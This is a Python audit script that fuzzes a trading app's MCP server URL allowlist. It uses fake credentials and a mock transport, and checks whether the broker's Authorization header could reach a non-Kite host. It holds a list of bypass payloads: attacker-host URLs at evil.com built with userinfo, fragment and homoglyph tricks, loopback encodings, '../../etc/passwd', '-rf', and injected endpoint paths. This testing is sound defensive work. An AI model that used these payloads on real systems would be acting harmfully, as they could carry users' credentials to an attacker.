"""X-risk: try to bypass the R-004 allowlist (broker_config_service.mcp_url_problem / validate_mcp_server and the
call-time check in mcp_sse_client.call_tool). For each candidate URL: (a) validator verdict at SAVE, (b) verdict at
CALL time, (c) what host httpx would actually contact, (d) a real call_tool() through the module's own test seam
(_TRANSPORT = a recording MockTransport) to see whether the Authorization header leaves for a non-Kite host.
FAKE credentials only; no network (the mock transport answers everything). The broker_accounts.json write in
mark_config_invalid is redirected to a temp file.

Run: cd D:/Projects/MarketMind/mia/athena/app/ai && python ../../../../docs/audit/2026-10/tools/X-risk/x2_mcp_allowlist_fuzz.py
"""
import json, os, sys, tempfile
from pathlib import Path

AI = Path(__file__).resolve().parents[5] / "mia" / "athena" / "app" / "ai"
sys.path.insert(0, str(AI))
os.environ["ZERODHA_API_KEY"] = "FAKEKEY"
os.environ["ZERODHA_ACCESS_TOKEN"] = "FAKETOKEN"
os.environ.pop("MIA_MCP_ALLOWED_HOSTS", None)

import httpx  # noqa: E402
from src.services import broker_config_service as bcs, mcp_sse_client as mc  # noqa: E402

bcs._CONFIG_PATH = Path(tempfile.mkdtemp(prefix="xr2_")) / "broker_accounts.json"
SEEN = []


def handler(request: httpx.Request) -> httpx.Response:
    SEEN.append({"host": request.url.host, "port": request.url.port, "auth": "Authorization" in request.headers})
    return httpx.Response(404)


mc._TRANSPORT = httpx.MockTransport(handler)
K = "mcp.kite.trade"
CASES = [
    f"https://{K}/sse",                                  # control: allowed
    f"https://{K.upper()}/sse",                           # case
    f"https://{K}./sse",                                  # trailing dot
    f"https://{K}:443/sse", f"https://{K}:0443/sse", f"https://{K}:8443/sse",
    f"https://{K}.evil.com/sse", f"https://evil.com/{K}/sse", f"https://evil.{K}/sse",
    f"https://{K}@evil.com/sse", f"https://evil.com@{K}/sse", f"https://user:pw@{K}/sse",
    f"https://{K}%40evil.com/sse", f"https://evil.com#@{K}/sse", f"https://evil.com?@{K}/sse",
    f"https://{K}#@evil.com/sse", f"https://{K}?x=@evil.com",
    f"https://{K}\\@evil.com/sse", f"https:\\\\evil.com\\sse", f"https:/{K}/sse", f"https:{K}/sse",
    "https://mcp.\u212aite.trade/sse",                    # KELVIN SIGN K: .lower() -> 'k'
    "https://mcp.kite\u3002trade/sse",                    # ideographic full stop
    "https://mcp.kite\uff0etrade/sse",                    # fullwidth full stop
    "https://mcp.kit\u0435.trade/sse",                    # Cyrillic e homoglyph
    "https://xn--mcp-kite-trade/sse",
    f"https://[{K}]/sse", "https://[::1]/sse", "https://127.0.0.1/sse", "https://2130706433/sse",
    "https://0x7f.1/sse", "https://localhost/sse", "https://localtest.me/sse",
    f"http://{K}/sse", f"HTTPS://{K}/sse", f"hTtPs://evil.com/sse", f" https://{K}/sse", f"https://{K}/sse\n",
    f"https://{K}\t.evil.com/sse", f"https://{K}%2e/sse", f"wss://{K}/sse",
    "kite-mcp-server", "evil.com", "evil.com:443", "../../etc/passwd", "-rf", "--help",
]


def save_verdict(u):
    try:
        bcs.validate_mcp_server(u)
        return "ACCEPTED"
    except ValueError as e:
        return f"refused: {e}"


rows = []
for u in CASES:
    try:
        hx = httpx.URL(u.strip()).host
    except Exception as e:
        hx = f"httpx error {type(e).__name__}"
    SEEN.clear()
    sse = mc.is_sse_url(u)
    result = mc.call_tool(u, "get_holdings", {}) if sse else "not SSE: legacy subprocess path (not executed)"
    leaked = [s for s in SEEN if s["auth"] and (s["host"] != K or s["port"] not in (None, 443))]
    rows.append({"url": u, "save": save_verdict(u), "call_time": bcs.mcp_url_problem(u) or "ALLOWED",
                 "is_sse_url": sse, "httpx_host": hx, "requests": SEEN[:], "CREDENTIAL_TO_NON_KITE": bool(leaked)})

# message-endpoint injection from an allowlisted server: the server-sent 'endpoint' path is appended to base
for data in ["@evil.com/m", ".evil.com/m", "//evil.com/m", ":8443/m", "https://evil.com/m", "/messages?x=1"]:
    base = f"https://{K}"
    ep = data if data.startswith("http") else base + data
    rows.append({"endpoint_event": data, "joined": ep, "call_time": bcs.mcp_url_problem(ep) or "ALLOWED",
                 "httpx_host": (lambda: httpx.URL(ep).host)()})

for r in rows:
    print(json.dumps(r, ensure_ascii=True))
print("ANY CREDENTIAL LEAK:", any(r.get("CREDENTIAL_TO_NON_KITE") for r in rows))
